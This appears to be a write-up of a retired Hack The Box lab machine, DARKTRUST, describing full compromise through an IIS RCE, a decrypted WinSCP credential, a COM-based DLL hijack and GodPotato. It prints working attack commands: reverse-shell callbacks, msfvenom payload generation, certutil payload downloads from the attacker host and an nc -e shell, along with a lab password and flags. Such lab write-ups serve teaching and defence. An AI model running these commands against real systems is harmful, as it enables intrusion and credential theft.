# DarkTrust-Writeup (Retired)

**Target:** 10.129.233.95 (DARKTRUST)\
**OS:** Windows Server 2025 Datacenter (build 10.0.26100)\
**Assessment Date:** 2026-12-10 to 2026-12-11\
**Difficulty:** Medium

## 1. Executive Summary

During this assessment, a single Windows Server 2025 host (DARKTRUST) was tested end-to-end, resulting in full compromise of the system from an unauthenticated starting position.

The initial foothold was obtained by exploiting an unauthenticated remote code execution vulnerability in IIS (tracked here as CVE-2026-142748, “NemesIIS”), which yielded execution as the service account `darktrust\svc_web`. From this position, a stored credential for the domain user `sarah` was recovered from a WinSCP configuration file and decrypted offline. That credential was valid for interactive (RDP) logon.

The RDP session was then used to exploit a second vulnerability (CVE-2026-88235, “TrustFall”), a privilege-escalation issue rooted in the fact that an RDP/INTERACTIVE logon is granted `ActivateLocal` rights on a CBS Session COM class. This was abused to perform an arbitrary file copy into a privileged search path, planting a malicious DLL that was loaded by the WMI provider host, yielding code execution as `NT AUTHORITY\NETWORK SERVICE` with `SeImpersonatePrivilege` enabled.

Finally, the enabled `SeImpersonatePrivilege` was leveraged with a Potato-family privilege escalation tool (GodPotato) to obtain a full `NT AUTHORITY\SYSTEM` shell, completing compromise of the host.

**Flags captured:**

| Flag | Value |
| --- | --- |
| user.txt | `30fcfa22a93375f0e3fd392340760440` |
| root.txt | `c9045594723f51a74a782e2be7a8746b` |

**Attack chain overview:**

```
Unauthenticated IIS RCE (CVE-2026-142748)
  -> darktrust\svc_web
  -> WinSCP.ini stored credential recovered and decrypted
  -> sarah : eHZGymcLkQnN7!
  -> RDP logon (grants INTERACTIVE SID)
  -> CBS Session COM abuse (CVE-2026-88235) to drop tzres.dll into System32\wbem
  -> systeminfo triggers WMI provider host to load the DLL
  -> NT AUTHORITY\NETWORK SERVICE, SeImpersonatePrivilege enabled
  -> GodPotato
  -> NT AUTHORITY\SYSTEM
```

## 2. Scope and Methodology

This engagement followed a standard black-box methodology: network reconnaissance and port scanning, service enumeration, vulnerability identification, exploitation, privilege escalation, and post-exploitation evidence collection. A single host was in scope.

## 3. Information Gathering

### 3.1 Port Scanning

A full TCP port scan was run against the target:

```
nmap -Pn -n -p- --min-rate 2000 -T4 10.129.233.95
```

**Results:**

| Port | State | Service |
| --- | --- | --- |
| 443/tcp | open | https |
| 3389/tcp | open | ms-wbt-server |

Note: port 80 was filtered on this instance. All web-based testing was therefore conducted over HTTPS (443) rather than plaintext HTTP.

### 3.2 Service Enumeration

HTTPS on port 443 negotiated HTTP/2, identified as IIS 10.0 via response headers, and disclosed `x-aspnet-version: 4.0.30319`. The page title returned was “DarkTrust Advisory”. RDP on 3389 disclosed a target name of `DARKTRUST` and a product version corresponding to build 10.0.26100.

Directory/file enumeration against the web root returned:

| Path | Status | Size | Notes |
| --- | --- | --- | --- |
| /default.aspx | 200 | 10,659 bytes |  |
| /index.html | 200 | 10,456 bytes | Matches the size of a known public proof-of-concept “vehicle” file for the IIS vulnerability below |
| /WEB\~1.CON | 404 | — | 8.3 short-name artifact, not resolvable |

The matching file size for `/index.html` against a known exploit staging file was the first indicator that the host was vulnerable to a specific, previously documented IIS RCE.

## 4. Exploitation — Initial Foothold

### 4.1 Vulnerability: CVE-2026-142748 (“NemesIIS”) — Unauthenticated IIS RCE

The target was found to be vulnerable to an unauthenticated remote code execution flaw in IIS. The published proof-of-concept operates by serving a .NET second-stage payload over HTTP, then sending a single crafted cookieless-session request that traverses into a WinSxS-hosted ASP.NET page. That page is manipulated into injecting VB.NET code which performs `Assembly.Load(WebClient.DownloadData(...)).EntryPoint.Invoke(0,{})`, causing the server to fetch and execute attacker-supplied .NET code.

**Exploitation steps:**

A local HTTP listener was stood up to serve the second-stage payload, and a listener was opened for the resulting reverse shell:

```
python3 poc.py --target https://10.129.233.95 \
    --callback 10.10.17.227:8000 --shell 10.10.17.227:4444 --insecure
```

**Observed output:**

```
[*] second stage fetched by 10.129.233.95
[*] request answered: 500 Internal Server Error
[*] shell connected from 10.129.233.95
```

**Shell verification:**

```
C:\>whoami
darktrust\svc_web
C:\>hostname
DarkTrust
```

This confirmed remote code execution as the service account `darktrust\svc_web`, achieved entirely pre-authentication.

### 4.2 User Flag

```
type C:\Users\svc_web\Desktop\user.txt
30fcfa22a93375f0e3fd392340760440
```

### 4.3 Initial Foothold Privilege Review

The resulting token for `svc_web` held only `SeChangeNotifyPrivilege` and `SeIncreaseWorkingSetPrivilege`, under a BATCH/CONSOLE LOGON context — a low-privilege service account with no direct path to further escalation from this shell alone.

## 5. Lateral Movement — Credential Recovery from WinSCP

With code execution as `svc_web`, the filesystem was searched for stored credentials. A WinSCP configuration file was located and read:

```
type "C:\Program Files\WinSCP\WinSCP.ini"
```

```ini
[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53
[Configuration\Security]
UseMasterPassword=0
```

WinSCP stores session passwords obfuscated (not strongly encrypted) using a simple reversible scheme (PWALG\_SIMPLE), keyed off the session’s username and hostname. Since the public `winscppasswd` PyPI package was no longer available, the decryption algorithm was reimplemented locally: each hex-encoded byte pair is decoded, then transformed as `~((hi<<4 | lo) ^ 0xA3) & 0xFF`, and the result is further unmasked using the known username/hostname key material.

**Decryption:**

```
python3 tools/winscp_decrypt.py A35C7F5C...E53 sarah dc.darktrust.htb
eHZGymcLkQnN7!
```

**Credential validity confirmed via RDP:**

```
nxc rdp 10.129.233.95 -u sarah -p 'eHZGymcLkQnN7!'
[+] DarkTrust\sarah:eHZGymcLkQnN7! (Pwn3d!)
```

This established a valid, interactive-capable credential set: `sarah : eHZGymcLkQnN7!`.

## 6. Privilege Escalation — CVE-2026-88235 (“TrustFall”)

### 6.1 Vulnerability Overview

The user `sarah` is a member only of the local “Remote Desktop Users” group, with no elevated rights of her own. However, logging on interactively over RDP grants a token containing the `NT AUTHORITY\INTERACTIVE` SID (`S-1-5-4`). This was confirmed in the resulting session:

```
whoami /groups
NT AUTHORITY\INTERACTIVE               S-1-5-4    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\REMOTE INTERACTIVE LOGON  S-1-5-14
```

The CBS (Component-Based Servicing) Session COM class grants `ActivateLocal` activation rights to any principal holding the INTERACTIVE SID. This design flaw (CVE-2026-88235) allows any interactively logged-on user, regardless of other privileges, to drive a privileged COM-based file-copy primitive capable of writing into protected system directories such as `System32\wbem`.

### 6.2 Exploit Build

The public proof-of-concept and a hijack DLL payload were compiled/generated locally:

```
cd tools/CVE-2026-88235/src
x86_64-w64-mingw32-gcc -o ../../../share/poc.exe poc.c -lole32 -luuid -municode
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.17.227 LPORT=9001 -f dll -o ../../../share/tzres.dll
```

### 6.3 Access Note — Headless RDP Operation

The RDP session required for this step was driven headlessly using `Xvfb :99`, `xfreerdp3` (with `/cert:ignore`), and `xdotool` for scripted keystrokes. An alternate shell option presented at logon was bypassed; option 15 was used to exit the restricted shell into a standard PowerShell session.

### 6.4 Payload Staging

Payloads were staged to the target over the existing `svc_web` shell from a local HTTP server:

```
certutil -urlcache -split -f http://10.10.17.227:8888/poc.exe      C:\Users\Public\poc.exe
certutil -urlcache -split -f http://10.10.17.227:8888/tzres.dll    C:\Users\Public\tzres.dll
certutil -urlcache -split -f http://10.10.17.227:8888/GodPotato.exe C:\Users\Public\gp.exe
certutil -urlcache -split -f http://10.10.17.227:8888/nc.exe       C:\Users\Public\nc.exe
```

### 6.5 Exploitation

From the `sarah` RDP session, the COM-based copy primitive was used to place the malicious DLL into the WMI binaries directory:

```
C:\Users\Public\poc.exe copy --src C:\Users\Public\tzres.dll --dst C:\Windows\System32\wbem\tzres.dll
[*] COPY DATA SUCCESS
target-exists: yes
```

It was confirmed that `C:\Windows\System32\wbem\tzres.dll` did not previously exist on the host (`Test-Path` returned `False` prior to the copy), confirming this was a clean DLL search-order hijack with no pre-existing file displaced.

The hijack was triggered from the `svc_web` shell by invoking a built-in utility known to load the WMI provider host, which resolves `tzres.dll` from the (now poisoned) `wbem` directory:

```
start /b systeminfo > C:\Users\Public\sysinfo2.txt
```

**Result:**

```
ERROR: The remote procedure call failed.
connect to [10.10.17.227] from [10.129.233.95] 57652
C:\Windows\System32>whoami
nt authority\network service
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
```

`systeminfo`’s own WMI query fails as a side effect of the hijack, but the reverse shell callback confirms successful code execution as `NT AUTHORITY\NETWORK SERVICE`, with `SeImpersonatePrivilege` enabled. The payload DLL loads inside the WMI provider host process rather than the IIS worker process, which is why the resulting identity is `NETWORK SERVICE` rather than `svc_web`.

## 7. Privilege Escalation to SYSTEM — GodPotato

With `SeImpersonatePrivilege` enabled, a Potato-family exploit (GodPotato) was used to coerce a privileged authentication and capture the resulting SYSTEM token:

```
C:\Users\Public\gp.exe -cmd "cmd /c C:\Users\Public\nc.exe 10.10.17.227 9002 -e cmd.exe"
```

**Output:**

```
[*] Find System Token : True
[*] CurrentUser: NT AUTHORITY\SYSTEM
```

**Verification:**

```
C:\Windows\System32>whoami
nt authority\system
```

## 8. Post-Exploitation — Root Flag

```
C:\Windows\System32>type C:\Users\Administrator\Desktop\root.txt
c9045594723f51a74a782e2be7a8746b
```

Full administrative compromise of the host was achieved and confirmed.

## 9. Additional Notes and Deviations

1. **Port 80 was filtered** on this target instance (differing from the originally provided reference walkthrough, which showed port 80 open). The NemesIIS proof-of-concept was instead run against `https://10.129.233.95` with `--insecure`; although the tool’s documentation noted HTTPS was untested, it functioned correctly without modification.
2. **The TrustFall copy primitive could not read Administrator-owned files directly.** Attempting `poc.exe copy --src C:\Users\Administrator\Desktop\root.txt ...` failed with `source does not exist`, because the proof-of-concept’s source-existence check executes in the calling user’s (`sarah`’s) security context, and she lacks rights to enumerate that directory. The root flag was instead read from the SYSTEM shell obtained via GodPotato.
3. **Microsoft Defender removed the dropped hijack DLL post-execution.** A later attempt to delete `C:\Windows\System32\wbem\tzres.dll` returned “Could Not Find”, confirming the file had already been quarantined automatically. No permanent modification was left on the target filesystem as a result.

## 10. Cleanup Performed

- RDP session was logged off (`logoff`).
- Local attacker-side listeners, HTTP server, Xvfb, and xfreerdp processes were terminated.
- The malicious `tzres.dll` was already removed by Defender; no original file existed at that path to restore.
- The following inert, user-writable artifacts remain on the target and should be removed by the system owner: `C:\Users\Public\poc.exe`, `C:\Users\Public\tzres.dll`, `C:\Users\Public\gp.exe`, `C:\Users\Public\nc.exe`, and TrustFall temporary directories under `C:\Users\sarah\poc-*`.

## 11. Remediation Recommendations

| # | Finding | Recommendation |
| --- | --- | --- |
| 1 | Unauthenticated RCE in IIS (CVE-2026-142748) | Apply the vendor security update addressing this CVE; restrict direct internet exposure of IIS management/legacy WinSxS paths where feasible; monitor for anomalous cookieless-session requests. |
| 2 | Plaintext-recoverable credentials stored via WinSCP | Avoid storing saved session passwords in WinSCP (or any client) on shared/service-accessible hosts; enforce use of a WinSCP master password, or migrate to key-based authentication and credential vaulting. |
| 3 | Reused/shared credential enabling lateral movement to a privileged logon type | Enforce unique credentials per account/service; restrict which accounts may authenticate interactively/via RDP; apply least-privilege RDP group membership. |
| 4 | CBS Session COM `ActivateLocal` rights granted via the INTERACTIVE SID (CVE-2026-88235) | Apply the vendor patch for this CVE; restrict interactive/RDP logon rights to only the accounts that require them; monitor for unexpected write activity in `System32\wbem` and other sensitive system directories. |
| 5 | `SeImpersonatePrivilege` available to a service-adjacent identity, enabling Potato-style SYSTEM escalation | Where feasible, run services under accounts without `SeImpersonatePrivilege`, or apply mitigations/monitoring for known Potato-family token-impersonation techniques. |

## 12. Appendix — Local Working Directory

```
~/hackthebox/darktrust/
├── user.txt, root.txt
├── DarkTrust-Writeup (this report)
├── darktrust_writeup.pdf/.txt  (originally provided reference walkthrough)
├── nmap_allports.txt, nmap_services.txt
├── https_index.txt
├── rdp_state1..7.png            (RDP automation evidence)
├── poc_nemesiis.py              (copy of the working foothold PoC)
├── tools/
│   ├── CVE-2026-142748-htb-lab/
│   ├── CVE-2026-88235/
│   └── winscp_decrypt.py
└── share/                       (payloads served to the target: poc.exe, tzres.dll, gp.exe, nc.exe)
```
